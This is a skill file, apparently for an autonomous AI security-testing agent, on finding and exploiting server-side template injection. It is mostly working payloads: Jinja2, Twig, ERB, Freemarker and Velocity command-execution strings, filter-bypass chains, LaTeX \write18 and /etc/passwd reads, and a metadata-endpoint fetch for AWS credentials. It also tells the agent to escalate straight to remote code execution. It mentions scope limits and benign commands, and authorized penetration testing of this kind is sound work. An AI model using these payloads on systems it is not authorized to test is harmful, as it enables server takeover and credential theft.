---
name: hunt-ssti
description: >
  Use when testing user inputs rendered by server-side template engines (Jinja2, Twig, Freemarker, ERB, Spring/Thymeleaf, Velocity, Mako, Smarty) in web pages, email previews, PDF generators, or CMS template editors. Do not use for client-side Angular/Vue template injection (use hunt-dom) or direct OS command injection (use hunt-rce).
---

# Server-Side Template Injection (SSTI) Testing

## Objective

Fingerprint server-side template engines accurately, differentiate sandboxed reflection from runtime evaluation, and escalate SSTI to verified RCE or XSS/SSRF impact.

## When To Use

- Name, bio, subject, invoice, PDF, email-template, or CMS preview fields where template syntax (`{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `*{7*7}`) may be evaluated server-side.
- **Do NOT use when** testing client-side `{{7*7}}` in browser-rendered Angular/Vue DOM (use `hunt-dom`) or direct OS command injection without a template engine (use `hunt-rce`).

## Workflow Steps

## Autonomous Testing Priority

**Escalate straight to RCE — don't stop at arithmetic detection.**

Arithmetic probes (`{{7*7}}→49`) confirm the injection point but are not proof of impact. The real goal is OS command execution. Arithmetic detection also fails silently when the app echoes the input back (e.g. inside an HTML attribute like `<input value="{{7*7}}">`), producing a false negative even when injection exists.

**Order of attack:**
1. **Try Jinja2 RCE first** (covers Python/Flask — the most common stack in modern web apps):
   ```
   {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
2. **If the endpoint is a traditional web form**, send as form-encoded body — NOT JSON:
   ```
   Content-Type: application/x-www-form-urlencoded
   field={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
   JSON bodies are silently ignored by form-processing endpoints (`request.form['field']` sees nothing).
3. **If Jinja2 fails**, try Twig (PHP/Symfony): `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
4. **Fall back to arithmetic detection** only to fingerprint the engine when RCE payloads fail.

**Proof:** Command output (`uid=N(user) gid=...`) in the response confirms RCE. If the output appears in HTML (inside a `<div>` or `<pre>`), that still counts — the format is irrelevant, the content is the evidence.

---

## 14. SSTI — SERVER-SIDE TEMPLATE INJECTION
> Easy to detect, high payout ($2K–$8K). Direct path to RCE.

### Detection Payloads (try all)
```
{{7*7}}          → 49 = Jinja2 / Twig
${7*7}           → 49 = Freemarker / Velocity / Mako (all use ${...})
<%= 7*7 %>       → 49 = ERB (Ruby)
*{7*7}           → 49 = Spring Thymeleaf
{{7*'7'}}        → 7777777 = Jinja2 (Python string repetition); 49 = Twig (numeric coercion of '7'). Differentiates Jinja2 from Twig.
```

### RCE Payloads

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Twig (PHP/Symfony):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**ERB (Ruby):**
```ruby
<%= `id` %>
```

### Length-constrained injection fields (profile name, display name, subject)
When the injectable field caps input length (a profile-name / display-name field is often ≤30-64 chars), the full `os.popen` one-liner won't fit — but detection and class-enumeration still do. Confirm with the short probe, then enumerate the gadget index in stages instead of one payload:
```python
{{ '7'*7 }}                                  # detection, fits anywhere
{{ [].__class__.__base__.__subclasses__() }} # dump class list, pick the index for subprocess.Popen/os
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate() }}
```
The reflected sink is frequently an **outbound email** (the account-update / confirmation mail rendering your name), not the web page — read the email body for the evaluated output. Disclosed: reports/125980 (profile-name → Jinja2 → confirmation email, length-limited).

### Where to Test
```
Name/bio/description fields, email templates, invoice name, PDF generators,
URL path parameters, search queries reflected in results, HTTP headers reflected
```

### CMS / "documentation" template-editor forms (authenticated)

Some SSTI lives behind a logged-in template editor (CMS "edit template" / product-template / email-template
preview). PortSwigger's *"SSTI using documentation"* class is this shape. Three things break a naive attempt:

1. **Fingerprint BEFORE firing RCE — the engine decides the syntax.** Do NOT assume Jinja2. Probe the
   whole matrix and read which one evaluates:
   ```
   ${7*7}  → 49  AND  #{7*7} → 49   ⇒ Freemarker (Java)   ← {{7*7}} does NOTHING here
   {{7*7}} → 49                      ⇒ Jinja2 / Twig
   <%= 7*7 %> → 49                   ⇒ ERB (Ruby)
   *{7*7}  → 49                      ⇒ Thymeleaf (Spring)
   ```
   If `{{7*7}}` renders literally but `${7*7}`→49, you are on **Freemarker** — stop sending `{{config...}}`.

2. **The record id is usually a QUERY param, not a body field.** The editor form posts back to
   `POST /…/template?productId=N` with the id in the URL. The BODY carries only
   `csrf`, `template`, and a `template-action` (`preview` | `save`). Putting the id in the body returns
   `400 "Missing product id"`. So keep the id in the query string (`?productId=N`) AND send a
   form-encoded body of `csrf=…&template=<PAYLOAD>&template-action=preview`.

3. **Re-fetch the CSRF each time and use `preview` to iterate.** GET the editor page to read a *fresh*
   `csrf` hidden field; `template-action=preview` renders your payload WITHOUT persisting (fast feedback
   loop). Switch to `template-action=save` only once the payload is right, then trigger the render
   (load the public page that uses the template) to fire the command.

   **Freemarker documentation RCE** (the documented `Execute` utility — this IS the intended technique):
   ```
   <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
   ```
   Velocity equivalent: `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`.

---

## Related Skills & Chains

- **`hunt-rce`** — SSTI is the easiest path to RCE on Python/Ruby/PHP/Java stacks because the template language already exposes the runtime. Chain primitive: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` or Freemarker `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` → unauthenticated RCE as the rendering worker. Always escalate fingerprint → class-walker → cmd exec.
- **`hunt-xss`** — When the template engine sandboxes the runtime (or you only get the rendered output back as HTML), the same `{{7*7}}` reflection often still yields stored XSS. Chain primitive: sandboxed Jinja2 SSTI without escapes → inject `<script>` into rendered email template → stored XSS hitting every recipient who views the message.
- **`hunt-ssrf`** — Template engines often expose URL fetchers/filters before they expose the runtime, giving you SSRF before RCE. Chain primitive: Twig `{{ include('http://169.254.169.254/latest/meta-data/iam/security-credentials/') }}` or Jinja2 with `url_for`/custom filters → AWS metadata exfil → cloud creds.
- **`hunt-file-upload`** — Office docs, SVGs, and email templates uploaded by the user are common SSTI surfaces (the server re-renders them). Chain primitive: upload a DOCX whose `word/document.xml` contains `${T(java.lang.Runtime).getRuntime().exec("id")}` to a Velocity/Freemarker-driven mail-merge → RCE.
- **`security-arsenal`** — Reach for the engine-specific escape payload tree: Jinja2 class-walker variants (`__subclasses__()[N]` index hunting), Twig `_self.env` registerUndefinedFilterCallback, Freemarker `?new()` Execute, ERB backticks, Velocity `$class.inspect`, Smarty `{php}...{/php}`, plus the WAF-bypass variants (`{{request|attr('application')|...}}`, Unicode escapes, `{%print(...)%}`).
- **`triage-validation`** — Apply the Pre-Severity Gate before claiming Critical RCE. A `{{7*7}} → 49` reflection inside a sandboxed engine (e.g., Twig sandbox mode, Jinja2 SandboxedEnvironment with no escape) is Medium SSTI, not Critical RCE. Prove `id`/OOB DNS callback with a unique marker before writing the report.

<!-- VULNIX-ADDED: Jinja2 attr/request filter bypasses for underscore/dot/quote WAFs & Handlebars/Pug prototype gadgets -->
### Modern Engine-Specific Bypasses (Jinja2 Filter-Chain & Handlebars)
When Jinja2 WAFs block `.`, `_`, `[`, or quotes inside `{{ ... }}`:
```python
# Bypass dot/underscore/bracket filters using |attr() + request.args / hex escapes:
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
# Or supply blocked strings via query parameters (?c=id) and reference request.args.c:
{{lipsum|attr(request.args.g)|attr(request.args.get)('os')|attr('popen')(request.args.c)|attr('read')()}}
```
For Node.js **Handlebars** (`{{#with ...}}`) or **Pug** (`#{...}`), probe `#{7*7}` (Pug) or prototype-lookup `{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{/with}}{{/with}}{{/with}}` when classic `{{7*7}}` is ignored.

<!-- VULNIX-ADDED: LaTeX / Server-Side Document Generation Injection -->
### LaTeX & Server-Side Document Generation Injection
When user-controlled fields (invoices, resumes, certificates, Markdown-to-PDF pipelines) are compiled by `pdflatex`, `xelatex`, `lualatex`, or `pandoc` with LaTeX:
- **Safe Syntax & File-Read Probing (`\input` / `\include` / `\lstinputlisting`):**
  - Probe benign TeX macro evaluation or local file inclusion into the rendered PDF:
    ```tex
    \input{/etc/hostname}
    \immediate\openin1=/etc/passwd \read1 to \line \line
    ```
  - Check whether the generated PDF renders the included file text or throws a TeX compilation error revealing the compiler path (`TeX Live`, `MiKTeX`, `xelatex`).
- **Command Execution (`\write18` when `--shell-escape` is enabled):**
  - Test benign read-only execution or OOB DNS/HTTP verification only when authorized in `scope.md`:
    ```tex
    \immediate\write18{id > /tmp/tex_proof.txt}
    ```
    Or read the output back into the PDF via `\input{/tmp/tex_proof.txt}` (or trigger an OOB callback if output is not rendered).
  - Note: By default modern TeX distributions disable unrestricted `\write18` unless `--shell-escape` is passed; if `\write18` is blocked, `\input` / `\openin` local file disclosure may still be exploitable.

<!-- VULNIX-ADDED: Class-specific System One verification criteria -->
## Verification (System One)

- **Distinguish Arithmetic/XSS from RCE**: `{{7*7}} -> 49` proves template evaluation (Medium if sandboxed), NOT Critical RCE. Confirm RCE with benign OS output (`uid=...`) or an OOB DNS/HTTP callback.
- **Echo vs Evaluation Check**: Ensure `49` is evaluated output rather than reflected input or static hint text.
- **LaTeX / Document-Gen Proof**: For TeX/PDF sinks, confirm rendered file content from `\input` or benign command output from `\write18` inside the compiled document (or OOB callback), not just a TeX syntax error.
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Use `id`, `whoami`, or OOB DNS tokens rather than destructive commands; restore saved CMS templates after testing.

<!-- VULNIX-ADDED: Worked Vulnix confirmed finding example -->
<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Locates template-rendered inputs (profiles, email/PDF templates, custom error pages, search reflections).
- **test-agent:** Sends polyglot/engine probes (`{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `{{7*'7'}}`), fingerprints Jinja2/Twig/Freemarker/ERB/Thymeleaf, and proves sandbox/RCE safely.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output

- **Type**: Unsandboxed Jinja2 SSTI to Remote Code Execution (CWE-1336)
- **Endpoint/Target**: `POST /api/v1/email/preview` (`subject` parameter)
- **Evidence**: `{{7*'7'}}` rendered `7777777` (confirming Python/Jinja2). Submitting `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` returned `uid=1000(app) gid=1000(app)` in the preview response.
- **Severity**: Critical (CVSS 9.8) — Arbitrary OS command execution on the rendering worker.
- **Reproduction Steps**:
  1. Send `subject={{7*'7'}}` to `POST /api/v1/email/preview` and observe `7777777`.
  2. Send `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` and observe OS `uid=` output.

<!-- VULNIX-ADDED: Vulnix sub-agent phase mapping -->
